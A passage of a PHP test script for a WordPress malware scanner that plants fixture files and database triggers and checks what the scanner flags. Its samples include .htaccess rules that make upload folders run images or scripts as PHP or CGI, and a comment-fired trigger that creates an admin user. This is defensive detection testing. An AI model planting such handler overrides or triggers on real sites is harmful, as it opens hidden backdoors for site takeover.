    'wp-content/uploads/d/.htaccess' => ["Options +Includes\nAddHandler server-parsed .jpg\n", 'CFG-HTACCESS-SSI'],
    'wp-content/uploads/e/.htaccess' => ["SetHandler application/x-httpd-php\n", 'CFG-HTACCESS-HANDLER'],
    'wp-content/uploads/f/.htaccess' => ["<FilesMatch \".*\">\nForceType application/x-httpd-php\n</FilesMatch>\n", 'CFG-HTACCESS-HANDLER'],
];
$mediumHidden = [
    'wp-content/uploads/run.pl' => ["print 1;\n", 'INV-SCRIPT-IN-UPLOADS'],
    'wp-content/uploads/sym.alfa' => ["#!/usr/bin/perl\nprint 1;\n", 'INV-SCRIPT-IN-UPLOADS'],
    'wp-content/uploads/g/.htaccess' => ["AddHandler application/x-httpd-php .alfa\n", 'CFG-HTACCESS-HANDLER'],
    'wp-content/uploads/h/.htaccess' => ["AddHandler cgi-script .pl\nOptions -Indexes\n", 'CFG-HTACCESS-CGI'],
];
$goodHidden = [
    $pluginH . 'b.css' => 'a{background:url("data:image/svg+xml,<?xml version=\'1.0\'?><svg/>")}',
    $pluginH . 'b.js' => 'var demo = "<?php echo 1; ?>", tag = "<?= $title ?>";',
    $pluginH . 'b.zip' => "PK\x03\x04" . $shellH,
    $pluginH . 'b.sql' => "INSERT INTO wp_posts VALUES ('" . $shellH . "');",
    $pluginH . 'b.tpl' => '<h1><?= $title ?></h1>',
    $pluginH . 'b.png' => "\x89PNG\r\n" . $xmp,
    'wp-content/uploads/ok.jpg' => $xmp . $jpeg,
    $pluginH . 'b.ttf' => "\x00\x01<? readable" . ' $O00O_O_ $O_OO0O_ $OOO0_O_' . "\x00\x02",
    'wp-content/uploads/ok.svg' => '<?xml version="1.0" encoding="UTF-8"?><svg/>',
    'wp-content/uploads/ok.txt' => 'Use <? echo 1; ?> for short tags.',
    'wp-content/uploads/i/.htaccess' => "Options -ExecCGI\nAddHandler cgi-script .php .pl .py .jsp .asp .sh .cgi\n",
    'wp-content/uploads/j/.htaccess' => "<FilesMatch \"\\.php$\">\nSetHandler \"proxy:unix:/run/php-fpm.sock|fcgi://localhost\"\n</FilesMatch>\n",
    'wp-content/uploads/k/.htaccess' => "<IfModule mime_module>\n  AddHandler application/x-httpd-ea-php81___lsphp .php .php8 .phtml\n</IfModule>\n",
    'wp-content/uploads/l/.htaccess' => "Options +ExecCGI\nAddHandler fcgid-script .php\n",
    'wp-content/uploads/m/.htaccess' => "<If \"%{REQUEST_URI} =~ m#\\.php$#\">\nSetHandler application/x-httpd-php\n</If>\n",
    'wp-content/uploads/n/.htaccess' => "SetHandler none\nOptions None\n",
];
foreach ($badHidden + $mediumHidden as $path => [$content]) {
    put($hidden, $path, $content);
}
foreach ($goodHidden as $path => $content) {
    put($hidden, $path, $content);
}
$scanHidden = function (int $level) use ($hidden, $clientH, $indicators): array {
    $options = new Options();
    $options->level = $level;
    $found = [];
    foreach ((new Scanner($clientH, $indicators, null, null, null, $options))->scan(Site::detect($hidden), null)->findings() as $finding) {
        $found[$finding->path][$finding->rule] = $finding;
    }
    return $found;
};
$foundH = $scanHidden(1);
foreach ($badHidden as $path => [, $rule]) {
    check("hidden code: {$rule} at {$path}", isset($foundH[$path][$rule]) && $foundH[$path][$rule]->rank() >= 3);
}
foreach ($mediumHidden as $path => [, $rule]) {
    check("hidden code: {$rule} at {$path} is medium", isset($foundH[$path][$rule]) && $foundH[$path][$rule]->severity === 'medium');
}
foreach ($goodHidden as $path => $content) {
    check("hidden code: quiet on {$path}", !isset($foundH[$path]));
}
check('short-tag code keeps its line number', $foundH[$pluginH . 'a.txt']['BEH-CODE-EXEC']->line === 3);
check('a .zip that is not an archive is still read at level 3', isset($scanHidden(3)[$pluginH . 'a.zip']['INV-HIDDEN-PHP']));
removeTree($hidden);

// Code stored in the database
$storedCode = function (array $rows, array $privileges, string $fail = ''): Report {
    $report = new Report();
    (new StoredCodeAuditor(new FakeMysql($rows, $privileges, $fail), 'wp_', $report))->audit();
    return $report;
};
$severities = function (Report $report): array {
    $found = [];
    foreach ($report->findings() as $finding) {
        $found[$finding->path] = $finding->rule . ' ' . $finding->severity;
    }
    ksort($found);
    return $found;
};
$allRights = [['TRIGGER', 'my\_site'], ['EVENT', 'my%'], ['EXECUTE', 'my_site']];
$stored = $storedCode([
    'TRIGGERS' => [
        ['name' => 'after_c', 'tbl_name' => 'wp_comments', 'timing' => 'AFTER', 'action' => 'INSERT', 'body' => "BEGIN IF NEW.comment_content LIKE '%SECRET-key%' THEN INSERT INTO `wp_users` (user_login, user_pass) VALUES ('SECRET-admin', \"SECRET-\\\"hash\"); END IF; END"],
        ['name' => 'opt', 'tbl_name' => 'wp_options', 'timing' => 'BEFORE', 'action' => 'UPDATE', 'body' => 'SET NEW.option_value = OLD.option_value'],
        ['name' => 'stock', 'tbl_name' => 'shop_items', 'timing' => 'AFTER', 'action' => 'INSERT', 'body' => 'UPDATE shop_total SET n = n + 1'],
    ],
    'EVENTS' => [['name' => 'back', 'state' => 'ENABLED', 'body' => 'UPDATE wp_2_options SET option_value = 0x534543524554'], ['name' => 'tidy', 'state' => 'ENABLED', 'body' => 'DELETE FROM shop_log']],
    'ROUTINES' => [['name' => 'add', 'state' => 'PROCEDURE', 'body' => 'INSERT INTO wp_usermeta VALUES (1)'], ['name' => 'total', 'state' => 'FUNCTION', 'body' => 'RETURN (SELECT COUNT(*) FROM wp_users)']],
], $allRights);
check('finds stored database code', $severities($stored) === ['db:event/back' => 'DB-EVENT high', 'db:event/tidy' => 'DB-EVENT medium', 'db:routine/add' => 'DB-ROUTINE high', 'db:routine/total' => 'DB-ROUTINE low',
    'db:trigger/after_c' => 'DB-TRIGGER high', 'db:trigger/opt' => 'DB-TRIGGER high', 'db:trigger/stock' => 'DB-TRIGGER medium']);
$storedText = json_encode(array_map(function ($f) {
    return $f->toArray();
}, $stored->findings()));
check('stored code hides quoted text', strpos($storedText, 'SECRET') === false && strpos($storedText, '0x53') === false && strpos($storedText, 'INSERT INTO `wp_users`') !== false);
$none = $storedCode([], $allRights);
check('database without stored code is quiet', $none->findings() === [] && $none->gaps === []);
check('missing database privileges are gaps', count($storedCode([], [['SELECT', 'my\_site'], ['TRIGGER', 'other']])->gaps) === 3);
check('failed trigger query is a gap', strpos(implode(' ', $storedCode([], $allRights, 'TRIGGERS')->gaps), 'triggers could not be checked') !== false);
$dbTrigger = sys_get_temp_dir() . '/wpavscan-trigger-' . bin2hex(random_bytes(4)) . '.sqlite';
$pdoTrigger = new \PDO('sqlite:' . $dbTrigger);
$pdoTrigger->exec('CREATE TABLE wp_users (ID INTEGER PRIMARY KEY, t TEXT); CREATE TABLE wp_comments (id INTEGER)');
$pdoTrigger->exec("CREATE TRIGGER stamp AFTER UPDATE ON wp_users FOR EACH ROW BEGIN UPDATE wp_users SET t = CURRENT_TIMESTAMP WHERE rowid = NEW.rowid; END");
$pdoTrigger->exec("CREATE TRIGGER evil AFTER INSERT ON wp_comments BEGIN INSERT INTO wp_users (t) VALUES ('x'); END");
$pdoTrigger = null;
$sqliteReport = new Report();
(new StoredCodeAuditor(new SqliteDatabase($dbTrigger), 'wp_', $sqliteReport))->audit();
check('finds SQLite triggers', $severities($sqliteReport) === ['db:trigger/evil' => 'DB-TRIGGER high'] && $sqliteReport->gaps === []);
unlink($dbTrigger);

echo "{$passed} passed, " . count($failed) . " failed\n";
foreach ($failed as $name) {
    echo "  FAILED: {$name}\n";
}
exit($failed === [] ? 0 : 1);
